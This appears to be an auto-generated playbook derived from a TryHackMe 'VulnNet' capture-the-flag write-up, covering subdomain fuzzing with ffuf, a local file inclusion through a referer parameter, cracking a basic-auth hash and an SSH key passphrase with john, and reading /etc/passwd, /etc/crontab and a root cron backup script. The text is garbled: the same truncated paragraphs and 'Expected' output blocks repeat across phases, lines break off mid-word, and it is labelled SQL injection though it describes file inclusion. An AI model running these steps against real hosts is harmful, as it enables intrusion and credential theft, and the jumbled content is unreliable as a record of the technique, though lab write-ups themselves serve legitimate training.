# VulnNet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7EC7DBF35FB53EC8`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/VulnNet/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe VulnNet room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe VulnNet room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for VulnNet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTTP On Port 80:
- HTTP On Port 80: (command 2)
- HTTP On Port 80: (command 3)
- www-data to server-management:

## Tools

nmap, ffuf, curl, netcat, file, john

## Phases

### analysis: HTTP On Port 80:

Fuzzing subdomain with ffuf: Add broadcast into /etc/hosts file: In http://vulnnet.thm/js/index7ed54732.js, this JavaScript revealed the subdomain that we just found via ffuf: In http://vulnnet.thm/js/indexd8338055.js, this JavaScript revealed the index.php accept referer GET parameter: In the broadcast subdomain, it'll prompt for a basic authentication, which is not useful at the moment: However in the referer GET parameter, it appears to be vulnerable to LFI, or Local File Inclusion. http://vu

Documented artifact:
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# cat /etc/hosts                        
127.0.0.1	localhost

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
{target_ip} vulnnet.thm broadcast.vulnnet.thm

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://vulnnet.thm/ -H "HOST: FUZZ.vulnnet.thm" -fw 1689
[...]
________________________________________________

 :: Method           : GET
 :: URL              : http://vulnnet.thm/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.vulnnet.thm
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response words: 1689
________________________________________________

broadcast               [Status: 401, Size: 468, Words: 42, Lines: 15, Duration: 202ms]
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# cat  developers_hash.txt
developers:[Redacted]
EOF
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt developers_hash.txt 
[...]
[Redacted]   (developers)     
[...]
...

### analysis: HTTP On Port 80: (command 2)

Fuzzing subdomain with ffuf: Add broadcast into /etc/hosts file: In http://vulnnet.thm/js/index7ed54732.js, this JavaScript revealed the subdomain that we just found via ffuf: In http://vulnnet.thm/js/indexd8338055.js, this JavaScript revealed the index.php accept referer GET parameter: In the broadcast subdomain, it'll prompt for a basic authentication, which is not useful at the moment: However in the referer GET parameter, it appears to be vulnerable to LFI, or Local File Inclusion. http://vu

```js
t.p="http://broadcast.vulnnet.thm",t(t.s=0)
```

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://vulnnet.thm/ -H "HOST: FUZZ.vulnnet.thm" -fw 1689
[...]
________________________________________________

 :: Method           : GET
 :: URL              : http://vulnnet.thm/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.vulnnet.thm
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response words: 1689
________________________________________________

broadcast               [Status: 401, Size: 468, Words: 42, Lines: 15, Duration: 202ms]
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# cat  developers_hash.txt
developers:[Redacted]
EOF
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt developers_hash.txt 
[...]
[Redacted]   (developers)     
[...]
...

### analysis: HTTP On Port 80: (command 3)

Fuzzing subdomain with ffuf: Add broadcast into /etc/hosts file: In http://vulnnet.thm/js/index7ed54732.js, this JavaScript revealed the subdomain that we just found via ffuf: In http://vulnnet.thm/js/indexd8338055.js, this JavaScript revealed the index.php accept referer GET parameter: In the broadcast subdomain, it'll prompt for a basic authentication, which is not useful at the moment: However in the referer GET parameter, it appears to be vulnerable to LFI, or Local File Inclusion. http://vu

```js
n.p="http://vulnnet.thm/index.php?referer=",n(n.s=0)
```

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://vulnnet.thm/ -H "HOST: FUZZ.vulnnet.thm" -fw 1689
[...]
________________________________________________

 :: Method           : GET
 :: URL              : http://vulnnet.thm/
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
 :: Header           : Host: FUZZ.vulnnet.thm
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response words: 1689
________________________________________________

broadcast               [Status: 401, Size: 468, Words: 42, Lines: 15, Duration: 202ms]
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# cat  developers_hash.txt
developers:[Redacted]
EOF
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt developers_hash.txt 
[...]
[Redacted]   (developers)     
[...]
...

### analysis: www-data to server-management:

Since the initial shell is www-data, our final goal is to escalate to root. In the /etc/passwd file, there are 2 users that are interesting: root, server-management Cronjob: We also saw there is a cronjob that might escalate to root: backupsrv.sh Looks like it's backuping user server-management Documents files. However, www-data can't read server-management user's file. Hence, we need to escalate to server-management first. First, let's find any files that are interesting for us of user server-m

```bash
cat /etc/passwd

root:x:0:0:root:/root:/bin/bash
[...]
server-management:x:1000:1000:server-management,,,:/home/server-management:/bin/bash
[...]
```

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# curl -u developers:[Redacted] http://broadcast.vulnnet.thm/actions/CB_BEATS_UPLOAD_DIR/ssh-backup.tar.gz -o ssh-backup.tar.gz
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# gunzip ssh-backup.tar.gz                                                               
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# tar -xf ssh-backup.tar 
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ls -lah               
[...]
-rw-------   1 nam  nam  1.8K Jan 24  2021 id_rsa
-rw-r--r--   1 root root 3.5K Jul 11 03:53 ssh-backup.tar
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ssh2john id_rsa > srvman_id_rsa.txt                          
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt srvman_id_rsa.txt  
[...]
[Redacted]     (id_rsa)     
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Vul

### analysis: www-data to server-management: (command 2)

Since the initial shell is www-data, our final goal is to escalate to root. In the /etc/passwd file, there are 2 users that are interesting: root, server-management Cronjob: We also saw there is a cronjob that might escalate to root: backupsrv.sh Looks like it's backuping user server-management Documents files. However, www-data can't read server-management user's file. Hence, we need to escalate to server-management first. First, let's find any files that are interesting for us of user server-m

```bash
cat /etc/crontab
[...]
# m h dom mon dow user	command
*/2   * * * *	root	/var/opt/backupsrv.sh
```

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# curl -u developers:[Redacted] http://broadcast.vulnnet.thm/actions/CB_BEATS_UPLOAD_DIR/ssh-backup.tar.gz -o ssh-backup.tar.gz
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# gunzip ssh-backup.tar.gz                                                               
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# tar -xf ssh-backup.tar 
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ls -lah               
[...]
-rw-------   1 nam  nam  1.8K Jan 24  2021 id_rsa
-rw-r--r--   1 root root 3.5K Jul 11 03:53 ssh-backup.tar
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ssh2john id_rsa > srvman_id_rsa.txt                          
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt srvman_id_rsa.txt  
[...]
[Redacted]     (id_rsa)     
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Vul

### analysis: www-data to server-management: (command 3)

Since the initial shell is www-data, our final goal is to escalate to root. In the /etc/passwd file, there are 2 users that are interesting: root, server-management Cronjob: We also saw there is a cronjob that might escalate to root: backupsrv.sh Looks like it's backuping user server-management Documents files. However, www-data can't read server-management user's file. Hence, we need to escalate to server-management first. First, let's find any files that are interesting for us of user server-m

```bash
cat /var/opt/backupsrv.sh
#!/bin/bash

# Where to backup to.
dest="/var/backups"

# What to backup.
cd /home/server-management/Documents
backup_files="*"

# Create archive filename.
day=$(date +%A)
hostname=$(hostname -s)
archive_file="$hostname-$day.tgz"

# Print start status message.
echo "Backing up $backup_files to $dest/$archive_file"
date
echo

# Backup the files using tar.
tar czf $dest/$archive_file $backup_files

# Print end status message.
echo
echo "Backup finished"
date

# Long listing of files in $dest to check file sizes.
ls -lh $dest
```

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# curl -u developers:[Redacted] http://broadcast.vulnnet.thm/actions/CB_BEATS_UPLOAD_DIR/ssh-backup.tar.gz -o ssh-backup.tar.gz
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# gunzip ssh-backup.tar.gz                                                               
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# tar -xf ssh-backup.tar 
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ls -lah               
[...]
-rw-------   1 nam  nam  1.8K Jan 24  2021 id_rsa
-rw-r--r--   1 root root 3.5K Jul 11 03:53 ssh-backup.tar
...
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# ssh2john id_rsa > srvman_id_rsa.txt                          
                                                                                                                      
┌──(root💀nam)-[~/ctf/thm/ctf/VulnNet]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt srvman_id_rsa.txt  
[...]
[Redacted]     (id_rsa)     
[...]
...
┌──(root💀nam)-[~/ctf/thm/ctf/Vul

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/VulnNet/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
